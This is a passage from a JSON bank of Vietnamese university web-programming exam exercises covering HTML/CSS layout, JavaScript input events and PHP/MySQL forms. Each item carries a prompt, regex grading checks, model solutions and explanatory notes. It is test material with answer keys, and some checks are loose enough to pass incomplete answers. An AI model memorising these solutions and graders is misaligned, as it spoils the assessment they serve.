   "source": "Đề HK191 câu 4 (2 điểm)",
   "prompt": "Viết `bai4.html` và `style.css` tạo bố cục rộng 700px nằm giữa màn hình:\n1. Tiêu đề \"Trường Đại Học Bách Khoa ĐHQG HCM\" căn giữa.\n2. Ảnh `banner.jpg` 700px × 200px.\n3. Cột trái 200px: danh sách liên kết Trang chủ, Giới thiệu, Tin tức, Liên hệ; bên phải cột có đường viền 1px.\n4. Cột phải 500px: tiêu đề \"Mô hình đào tạo\", bảng 3 cột \"Đại học\", \"Sau đại học\", \"CT Liên kết quốc tế\", hàng dưới là địa chỉ website.",
   "checks": [
    {
     "t": "Liên kết tệp `style.css`",
     "r": "<link[^>]+style\\.css"
    },
    {
     "t": "Khung 700px canh giữa",
     "r": "width\\s*:\\s*700px[\\s\\S]*margin\\s*:[^;]*auto|margin\\s*:[^;]*auto[\\s\\S]*width\\s*:\\s*700px"
    },
    {
     "t": "Ảnh có `src` và `alt`",
     "r": "<img[^>]+alt="
    },
    {
     "t": "Ảnh 700×200",
     "r": "200(px)?"
    },
    {
     "t": "Cột trái có viền phải",
     "r": "border-right"
    },
    {
     "t": "Tính viền vào chiều rộng (`box-sizing` hoặc 199px)",
     "r": "box-sizing|199px|499px"
    },
    {
     "t": "Hai cột",
     "r": "float|flex"
    },
    {
     "t": "Bảng có `<th>`",
     "r": "<th"
    }
   ],
   "files": [
    {
     "name": "bai4.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Bài 4</title>\n  <link rel=\"stylesheet\" href=\"style.css\">\n</head>\n<body>\n  <div class=\"wrapper\">\n    <h1>Trường Đại Học Bách Khoa ĐHQG HCM</h1>\n    <img class=\"banner\" src=\"banner.jpg\" alt=\"Banner của trường\">\n    <div class=\"left\">\n      <ul>\n        <li><a href=\"#\">Trang chủ</a></li>\n        <li><a href=\"#\">Giới thiệu</a></li>\n        <li><a href=\"#\">Tin tức</a></li>\n        <li><a href=\"#\">Liên hệ</a></li>\n      </ul>\n    </div>\n    <div class=\"right\">\n      <h2>Mô hình đào tạo</h2>\n      <table border=\"1\">\n        <tr><th>Đại học</th><th>Sau đại học</th><th>CT Liên kết quốc tế</th></tr>\n        <tr>\n          <td>Website: www.aao.hcmut.edu.vn</td>\n          <td>Website: www.pgs.hcmut.edu.vn</td>\n          <td>Website: oisp.hcmut.edu.vn</td>\n        </tr>\n      </table>\n    </div>\n  </div>\n</body>\n</html>"
    },
    {
     "name": "style.css",
     "code": "* { box-sizing: border-box; }\n.wrapper { width: 700px; margin: 0 auto; }\nh1, h2 { text-align: center; }\nh1 { font-size: 24px; }\nh2 { font-size: 18px; }\n.banner { width: 700px; height: 200px; display: block; background: #dddddd; }\n.left  { width: 200px; float: left; border-right: 1px solid black; }\n.right { width: 500px; float: left; padding: 0 10px; }\ntable { width: 100%; text-align: center; font-size: 13px; }"
    }
   ],
   "expect": "",
   "why": "**Bẫy:** 200 + 500 = 700 đã vừa khít. Thêm viền 1px mà không có `box-sizing: border-box` thì cột phải rớt xuống dòng.\n`display: block` cho ảnh để không có khe hở phía dưới.",
   "lang": [
    "HTML",
    "CSS"
   ]
  },
  {
   "id": "rwd-colors",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Viết CSS theo yêu cầu cho trang có sẵn",
   "source": "Đề HK212 câu 2; đề HK222 câu 1 (1 điểm)",
   "prompt": "Cho trang HTML sẵn. Viết phần CSS để:\n1. Toàn trang dùng phông Arial.\n2. Nền trắng; khi màn hình rộng **tối đa 768px** thì nền đỏ.\n3. Mọi `h1`, `h2` chữ xanh dương (blue).\n4. Mỗi mục `li` có đường kẻ dưới 2px, liền, màu vàng.",
   "checks": [
    {
     "t": "Phông chữ cho toàn trang",
     "r": "font-family\\s*:\\s*[\"']?arial"
    },
    {
     "t": "`@media` với `max-width: 768px`",
     "r": "@media[^{]*max-width\\s*:\\s*768px"
    },
    {
     "t": "Nền đỏ trong `@media`",
     "r": "@media[\\s\\S]*background(-color)?\\s*:\\s*red"
    },
    {
     "t": "Gộp bộ chọn `h1, h2`",
     "r": "h1\\s*,\\s*h2\\s*\\{[^}]*color\\s*:\\s*blue"
    },
    {
     "t": "Kẻ dưới bằng `border-bottom`",
     "r": "border-bottom\\s*:[^;]*yellow"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<h1>Bộ môn Hệ thống &amp; Mạng máy tính</h1>\n<article id=\"teaching-list\">\n  <h2>Giảng dạy</h2>\n  <ul>\n    <li>Mạng máy tính</li>\n    <li>Mật mã và An ninh mạng</li>\n    <li>Lập trình web</li>\n  </ul>\n</article>\n<p class=\"contact\">Khoa KH &amp; KT Máy tính</p>"
    },
    {
     "name": "style.css",
     "code": "* { font-family: Arial, sans-serif; }\nbody { background-color: white; }\n@media screen and (max-width: 768px) {\n  body { background-color: red; }\n}\nh1, h2 { color: blue; }\nli { border-bottom: 2px solid yellow; }"
    }
   ],
   "starter": {
    "index.html": "<h1>Bộ môn Hệ thống &amp; Mạng máy tính</h1>\n<article id=\"teaching-list\">\n  <h2>Giảng dạy</h2>\n  <ul>\n    <li>Mạng máy tính</li>\n    <li>Mật mã và An ninh mạng</li>\n    <li>Lập trình web</li>\n  </ul>\n</article>\n<p class=\"contact\">Khoa KH &amp; KT Máy tính</p>"
   },
   "expect": "",
   "why": "Mỗi ý 0,25 điểm. Lỗi hay gặp: quên cặp ngoặc nhọn **ngoài** của `@media`, viết `@media` trước quy tắc nền trắng, dùng `bgcolor`.",
   "lang": [
    "CSS"
   ]
  },
  {
   "id": "max-three",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.1.2",
   "kind": "web",
   "title": "Tìm số lớn nhất khi đang gõ",
   "source": "Đề HK212 câu 3 (2 điểm)",
   "prompt": "Viết trang có 3 ô nhập số. Mỗi khi người dùng thay đổi một ô, dòng \"Kết quả:\" hiện ngay **số lớn nhất** trong ba số, không cần bấm nút.",
   "checks": [
    {
     "t": "Ba ô nhập số",
     "r": "(type=[\"']number[\"'][\\s\\S]*){3}"
    },
    {
     "t": "Bắt sự kiện `input`",
     "r": "oninput|[\"']input[\"']"
    },
    {
     "t": "Lấy giá trị bằng `.value`",
     "r": "\\.value"
    },
    {
     "t": "Dùng `Math.max` hoặc so sánh bằng if",
     "r": "Math\\.max|if\\s*\\("
    },
    {
     "t": "Ghi kết quả vào trang",
     "r": "innerHTML|textContent"
    }
   ],
   "files": [
    {
     "name": "index.html",
     "code": "<!DOCTYPE html>\n<html lang=\"vi\">\n<head>\n  <meta charset=\"UTF-8\">\n  <title>Số lớn nhất</title>\n</head>\n<body>\n  <h3>Tìm số lớn nhất</h3>\n  <h4>Số #1</h4><input type=\"number\" id=\"so1\" oninput=\"timMax()\">\n  <h4>Số #2</h4><input type=\"number\" id=\"so2\" oninput=\"timMax()\">\n  <h4>Số #3</h4><input type=\"number\" id=\"so3\" oninput=\"timMax()\">\n  <p><b>Kết quả:</b> <span id=\"kq\"></span></p>\n  <script>\n    function timMax() {\n      var a = Number(document.getElementById(\"so1\").value);\n      var b = Number(document.getElementById(\"so2\").value);\n      var c = Number(document.getElementById(\"so3\").value);\n      document.getElementById(\"kq\").textContent = Math.max(a, b, c);\n    }\n  </script>\n</body>\n</html>"
    }
   ],
   "expect": "",
   "why": "`oninput` chạy ở **mỗi lần gõ**; `onchange` chỉ chạy khi rời ô.\nNếu tự so sánh bằng `if` thì phải đổi sang số: chuỗi `\"9\" > \"10\"` là đúng.\nÔ trống được tính là 0. Muốn chặt hơn, chỉ tính khi cả ba ô đã có số.",
   "lang": [
    "JavaScript"
   ]
  },
  {
   "id": "articles",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Danh sách và thêm bài viết",
   "source": "Đề HK191 câu 6 (3 điểm)",
   "prompt": "CSDL `news`, bảng `articles(id, title, author, content)`, `id` tự tăng. Kết nối: localhost, root, 123456.\n1. Hiện mọi bài viết.\n2. Form thêm bài viết: Tiêu đề, Tác giả, Nội dung; nút \"Thêm bài viết\" và \"Nhập lại\".\n3. Nếu có trường rỗng: hiện \"Lỗi dữ liệu\" màu đỏ, **giữ lại** những thông tin đã nhập.\nViết trong một tệp.",
   "checks": [
    {
     "t": "Kết nối đúng tham số, chọn CSDL `news`",
     "r": "mysqli_connect\\([\\s\\S]*news|PDO\\([\\s\\S]*news"
    },
    {
     "t": "Kiểm tra POST và trường rỗng",
     "r": "(REQUEST_METHOD|isset)[\\s\\S]*(==\\s*[\"']{2}|empty)"
    },
    {
     "t": "Hiện \"Lỗi dữ liệu\"",
     "r": "Lỗi dữ liệu"
    },
    {
     "t": "`INSERT INTO articles`",
     "r": "insert\\s+into\\s+articles"
    },
    {
     "t": "Prepared statement",
     "r": "prepare\\("
    },
    {
     "t": "Giữ lại dữ liệu bằng `value` và nội dung `textarea`",
     "r": "value=[\"'][^\"']*<\\?[\\s\\S]*<textarea[^>]*><\\?"
    },
    {
     "t": "`SELECT` và vòng lặp hiện bài viết",
     "r": "select[\\s\\S]*from\\s+articles[\\s\\S]*(while|foreach)"
    },
    {
     "t": "Nút submit và reset",
     "r": "Thêm bài viết[\\s\\S]*Nhập lại"
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"123456\", \"news\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\nmysqli_set_charset($conn, \"utf8mb4\");\n\n$title = $author = $content = \"\";\n$loi = false;\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $title   = trim($_POST[\"title\"] ?? \"\");\n    $author  = trim($_POST[\"author\"] ?? \"\");\n    $content = trim($_POST[\"content\"] ?? \"\");\n\n    if ($title == \"\" || $author == \"\" || $content == \"\") {\n        $loi = true;\n    } else {\n        $st = $conn->prepare(\"INSERT INTO articles (title, author, content) VALUES (?, ?, ?)\");\n        $st->bind_param(\"sss\", $title, $author, $content);\n        $st->execute();\n        header(\"Location: index.php\");\n        exit;\n    }\n}\n$rs = mysqli_query($conn, \"SELECT * FROM articles\");\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Bài viết</title></head>\n<body>\n  <table border=\"1\">\n    <tr><th>ID</th><th>Tiêu đề</th><th>Tác giả</th><th>Nội dung</th></tr>\n    <?php while ($r = mysqli_fetch_assoc($rs)): ?>\n      <tr>\n        <td><?= $r[\"id\"] ?></td>\n        <td><?= htmlspecialchars($r[\"title\"]) ?></td>\n        <td><?= htmlspecialchars($r[\"author\"]) ?></td>\n        <td><?= htmlspecialchars($r[\"content\"]) ?></td>\n      </tr>\n    <?php endwhile; ?>\n  </table>\n\n  <h2>Thêm bài viết</h2>\n  <?php if ($loi): ?><p style=\"color:red\">Lỗi dữ liệu</p><?php endif; ?>\n  <form method=\"post\">\n    <p>Tiêu đề: <input type=\"text\" name=\"title\" value=\"<?= htmlspecialchars($title) ?>\"></p>\n    <p>Tác giả: <input type=\"text\" name=\"author\" value=\"<?= htmlspecialchars($author) ?>\"></p>\n    <p>Nội dung: <textarea name=\"content\"><?= htmlspecialchars($content) ?></textarea></p>\n    <button type=\"submit\">Thêm bài viết</button>\n    <button type=\"reset\">Nhập lại</button>\n  </form>\n</body>\n</html>\n<?php mysqli_close($conn); ?>"
    }
   ],
   "expect": "Để trống Tiêu đề, nhập Tác giả \"Nguyễn Văn A\": hiện \"Lỗi dữ liệu\", ô Tác giả vẫn còn \"Nguyễn Văn A\".",
   "why": "Dạng \"danh sách + form thêm + báo lỗi\" ra gần như mỗi năm (articles, movies, students). Thuộc khung này là làm được cả ba đề.\nĐáp án của trường ghép chuỗi vào SQL. Bạn dùng prepared statement thì an toàn hơn.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "movies",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Thêm phim với select và radio giữ lựa chọn",
   "source": "Đề HK192 câu 6 (2,5 điểm); đề HK212 lớp CN câu 5",
   "prompt": "CSDL `movies`, bảng `info(id, title, year, rating)`. Viết trang \"Thêm phim mới\":\n1. Ô Tên phim; hộp chọn Năm phát hành từ 1990 đến 2020 (dùng vòng lặp); 5 nút radio Xếp hạng 1–5.\n2. Thiếu dữ liệu: hiện \"Lỗi dữ liệu\" và giữ nguyên lựa chọn cũ của **select và radio**.\n3. Đủ dữ liệu: thêm vào CSDL.",
   "checks": [
    {
     "t": "Vòng lặp in các `<option>`",
     "r": "for\\s*\\([\\s\\S]*<option"
    },
    {
     "t": "Giữ select bằng `selected`",
     "r": "selected"
    },
    {
     "t": "Giữ radio bằng `checked`",
     "r": "checked"
    },
    {
     "t": "Kiểm tra dữ liệu rỗng",
     "r": "==\\s*[\"']{2}|empty\\("
    },
    {
     "t": "`INSERT INTO info`",
     "r": "insert\\s+into\\s+info"
    },
    {
     "t": "Prepared statement",
     "r": "prepare\\("
    },
    {
     "t": "Hiện \"Lỗi dữ liệu\"",
     "r": "Lỗi dữ liệu"
    }
   ],
   "files": [
    {
     "name": "add.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"123456\", \"movies\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\n\n$title  = trim($_POST[\"title\"] ?? \"\");\n$year   = (int)($_POST[\"year\"] ?? 0);\n$rating = (int)($_POST[\"rating\"] ?? 0);\n$msg = \"\";\n\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    if ($title == \"\" || $year < 1990 || $year > 2020 || $rating < 1 || $rating > 5) {\n        $msg = \"Lỗi dữ liệu\";\n    } else {\n        $st = $conn->prepare(\"INSERT INTO info (title, year, rating) VALUES (?, ?, ?)\");\n        $st->bind_param(\"sii\", $title, $year, $rating);\n        $st->execute();\n        $msg = \"Đã thêm phim\";\n        $title = \"\";\n        $year = $rating = 0;\n    }\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Thêm phim</title></head>\n<body>\n  <h2>Thêm phim mới</h2>\n  <p><?= $msg ?></p>\n  <form method=\"post\">\n    <p>Tên phim: <input type=\"text\" name=\"title\" value=\"<?= htmlspecialchars($title) ?>\"></p>\n    <p>Năm phát hành:\n      <select name=\"year\">\n        <?php for ($i = 1990; $i <= 2020; $i++): ?>\n          <option value=\"<?= $i ?>\" <?= $i == $year ? \"selected\" : \"\" ?>><?= $i ?></option>\n        <?php endfor; ?>\n      </select>\n    </p>\n    <p>Xếp hạng:\n      <?php for ($i = 1; $i <= 5; $i++): ?>\n        <input type=\"radio\" name=\"rating\" value=\"<?= $i ?>\" <?= $i == $rating ? \"checked\" : \"\" ?>> <?= $i ?>\n      <?php endfor; ?>\n    </p>\n    <input type=\"submit\" value=\"Thêm phim\">\n    <input type=\"reset\" value=\"Nhập lại\">\n  </form>\n</body>\n</html>"
    }
   ],
   "expect": "Chọn năm 2015, xếp hạng 4, bỏ trống tên → \"Lỗi dữ liệu\", năm vẫn là 2015 và nút 4 vẫn được chọn.",
   "why": "**select** giữ lựa chọn bằng `selected`, **radio/checkbox** bằng `checked`. Đáp án đề HK212 lớp CN ghi nhầm `selected` cho radio, đừng học theo.\nMẫu ngắn: `<?= $i == $year ? \"selected\" : \"\" ?>`.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "quiz-app",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Bài kiểm tra trắc nghiệm từ CSDL",
   "source": "Đề HK212 câu 6; đề HK222 câu 6 (2,5 điểm)",
   "prompt": "CSDL `tracnghiem`, bảng `cauhoi(id, cauhoi, luachon_a, luachon_b, luachon_c, luachon_d, dapan)`, `dapan` là 'A', 'B', 'C' hoặc 'D'.\n1. Hiện mọi câu hỏi, mỗi câu 4 nút radio, cuối trang có nút \"Nộp bài\".\n2. Khi nộp: hiện \"Kết quả: x/y đáp án đúng\".",
   "checks": [
    {
     "t": "Kết nối và `SELECT` từ `cauhoi`",
     "r": "select[\\s\\S]*from\\s+cauhoi"
    },
    {
     "t": "Tên radio khác nhau theo từng câu",
     "r": "name=[\"'][^\"']*<\\?|name=[\"'][^\"']*\\$|name=[\"']\\w+\\["
    },
    {
     "t": "Bốn lựa chọn A–D",
     "r": "luachon_a[\\s\\S]*luachon_d|foreach[\\s\\S]*luachon_"
    },
    {
     "t": "Kiểm tra đã nộp bài",
     "r": "isset\\(\\s*\\$_POST|REQUEST_METHOD"
    },
    {
     "t": "So sánh với `dapan`",
     "r": "dapan"
    },
    {
     "t": "Đếm số câu đúng",
     "r": "\\+\\+|\\+\\s*1|\\+=\\s*1"
    },
    {
     "t": "Không lỗi khi bỏ trống câu (`isset` hoặc `??`)",
     "r": "\\?\\?|isset"
    },
    {
     "t": "In kết quả x/y",
     "r": "Kết quả"
    }
   ],
   "files": [
    {
     "name": "index.php",
     "code": "<?php\n$conn = mysqli_connect(\"localhost\", \"root\", \"\", \"tracnghiem\");\nif (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\nmysqli_set_charset($conn, \"utf8mb4\");\n$rs = mysqli_query($conn, \"SELECT * FROM cauhoi\");\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Bài kiểm tra</title></head>\n<body>\n<h1>Bài kiểm tra</h1>\n<?php if (isset($_POST[\"submit\"])) {\n    $dung = 0;\n    $tong = 0;\n    while ($row = mysqli_fetch_assoc($rs)) {\n        $tong++;\n        if (($_POST[\"tl_\" . $row[\"id\"]] ?? \"\") == $row[\"dapan\"]) $dung++;\n    }\n    echo \"<p><b>Kết quả: $dung/$tong đáp án đúng</b></p>\";\n} else { ?>\n  <form method=\"post\">\n    <?php $i = 1; while ($row = mysqli_fetch_assoc($rs)) { ?>\n      <p>Câu <?= $i++ ?>. <?= htmlspecialchars($row[\"cauhoi\"]) ?></p>\n      <?php foreach (array(\"A\", \"B\", \"C\", \"D\") as $c) { ?>\n        <p>\n          <input type=\"radio\" name=\"tl_<?= $row[\"id\"] ?>\" value=\"<?= $c ?>\">\n          <?= $c ?>. <?= htmlspecialchars($row[\"luachon_\" . strtolower($c)]) ?>\n        </p>\n      <?php } ?>\n    <?php } ?>\n    <input type=\"submit\" name=\"submit\" value=\"Nộp bài\">\n  </form>\n<?php } ?>\n</body>\n</html>\n<?php mysqli_close($conn); ?>"
    }
   ],
   "expect": "5 câu, trả lời đúng 3 câu, bỏ trống 1 câu → \"Kết quả: 3/5 đáp án đúng\".",
   "why": "1. Mỗi câu phải có `name` riêng (`tl_1`, `tl_2`…), nếu không cả bài chỉ chọn được một nút.\n2. Đặt tên theo **id câu hỏi** an toàn hơn theo số thứ tự.\n3. Không in `dapan` ra HTML, vì người làm bài có thể xem mã nguồn trang.\nBarem: kết nối 0,5; lấy dữ liệu 0,5; trình bày 0,5; tính điểm 1,0.",
   "lang": [
    "PHP",
    "SQL"
   ]
  },
  {
   "id": "register-db",
   "group": "Câu viết mã trong đề cũ",
   "lo": "L.O.3.3",
   "kind": "php",
   "title": "Đăng ký thành viên lưu CSDL",
   "source": "Đề HK221 câu 6 (3 điểm)",
   "prompt": "CSDL `portal`, bảng `users(id, username, full_name, email, password, gender)`. Viết phần PHP xử lý của trang đăng ký:\n1. username 3–20 ký tự; full_name 5–50 ký tự; email đúng định dạng; mật khẩu không rỗng và khớp ô nhập lại.\n2. username và email chưa có trong bảng.\n3. Đúng: lưu và hiện \"Đăng ký thành công\". Sai: hiện \"Lỗi dữ liệu\".\nForm gửi POST với các tên: username, full_name, email, gender, password, re_password.",
   "checks": [
    {
     "t": "Kiểm tra độ dài username 3–20",
     "r": "3[\\s\\S]*20"
    },
    {
     "t": "Kiểm tra độ dài full_name 5–50",
     "r": "5[\\s\\S]*50"
    },
    {
     "t": "Kiểm tra email",
     "r": "FILTER_VALIDATE_EMAIL|preg_match"
    },
    {
     "t": "So hai mật khẩu",
     "r": "re_password"
    },
    {
     "t": "Tìm trùng: `WHERE username = ? OR email = ?`",
     "r": "username\\s*=\\s*\\?\\s*or\\s*email\\s*=\\s*\\?"
    },
    {
     "t": "Băm mật khẩu bằng `password_hash`",
     "r": "password_hash"
    },
    {
     "t": "`INSERT INTO users` với prepared statement",
     "r": "prepare\\([\\s\\S]*insert\\s+into\\s+users"
    },
    {
     "t": "Hiện hai thông báo đúng yêu cầu",
     "r": "Đăng ký thành công[\\s\\S]*|Lỗi dữ liệu"
    }
   ],
   "files": [
    {
     "name": "register.php",
     "code": "<?php\n$msg = \"\";\nif ($_SERVER[\"REQUEST_METHOD\"] == \"POST\") {\n    $u  = trim($_POST[\"username\"] ?? \"\");\n    $fn = trim($_POST[\"full_name\"] ?? \"\");\n    $em = trim($_POST[\"email\"] ?? \"\");\n    $g  = $_POST[\"gender\"] ?? \"\";\n    $pw = $_POST[\"password\"] ?? \"\";\n    $re = $_POST[\"re_password\"] ?? \"\";\n\n    $ok = mb_strlen($u) >= 3 && mb_strlen($u) <= 20\n       && mb_strlen($fn) >= 5 && mb_strlen($fn) <= 50\n       && filter_var($em, FILTER_VALIDATE_EMAIL)\n       && in_array($g, array(\"Nam\", \"Nu\"))\n       && $pw != \"\" && $pw === $re;\n\n    if ($ok) {\n        $conn = mysqli_connect(\"localhost\", \"root\", \"\", \"portal\");\n        if (!$conn) die(\"Lỗi kết nối: \" . mysqli_connect_error());\n        mysqli_set_charset($conn, \"utf8mb4\");\n\n        $st = $conn->prepare(\"SELECT id FROM users WHERE username = ? OR email = ?\");\n        $st->bind_param(\"ss\", $u, $em);\n        $st->execute();\n        if ($st->get_result()->num_rows > 0) $ok = false;\n    }\n    if ($ok) {\n        $hash = password_hash($pw, PASSWORD_DEFAULT);\n        $st = $conn->prepare(\"INSERT INTO users (username, full_name, email, password, gender) VALUES (?, ?, ?, ?, ?)\");\n        $st->bind_param(\"sssss\", $u, $fn, $em, $hash, $g);\n        $st->execute();\n    }\n    $msg = $ok ? \"Đăng ký thành công\" : \"Lỗi dữ liệu\";\n}\n?>\n<!DOCTYPE html>\n<html lang=\"vi\">\n<head><meta charset=\"UTF-8\"><title>Đăng ký</title></head>\n<body>\n  <h1>Đăng ký thành viên</h1>\n  <p><?= $msg ?></p>\n  <form method=\"post\">\n    <p>Tên đăng nhập: <input type=\"text\" name=\"username\"></p>\n    <p>Tên đầy đủ: <input type=\"text\" name=\"full_name\"></p>\n    <p>Email: <input type=\"text\" name=\"email\"></p>\n    <p>Giới tính:\n      <input type=\"radio\" name=\"gender\" value=\"Nam\"> Nam\n      <input type=\"radio\" name=\"gender\" value=\"Nu\"> Nữ</p>\n    <p>Mật khẩu: <input type=\"password\" name=\"password\"></p>\n    <p>Nhập lại mật khẩu: <input type=\"password\" name=\"re_password\"></p>\n    <input type=\"submit\" value=\"Đăng ký\">\n  </form>\n</body>\n</html>"
    }
   ],
   "expect": "Trùng username đã có → \"Lỗi dữ liệu\". Hai mật khẩu khác nhau → \"Lỗi dữ liệu\". Hợp lệ → thêm một dòng, mật khẩu đã được băm.",
   "why": "Đáp án của trường dùng `md5` và ghép chuỗi SQL. `password_hash` và prepared statement an toàn hơn và vẫn đúng yêu cầu.\nBarem: giao diện 0,5; kết nối 0,5; kiểm tra dữ liệu 0,5; kiểm tra trùng 0,5; thêm vào CSDL 0,5; thông báo 0,5.",
   "lang": [
    "PHP",
    "SQL"
   ]
  }
 ]
};
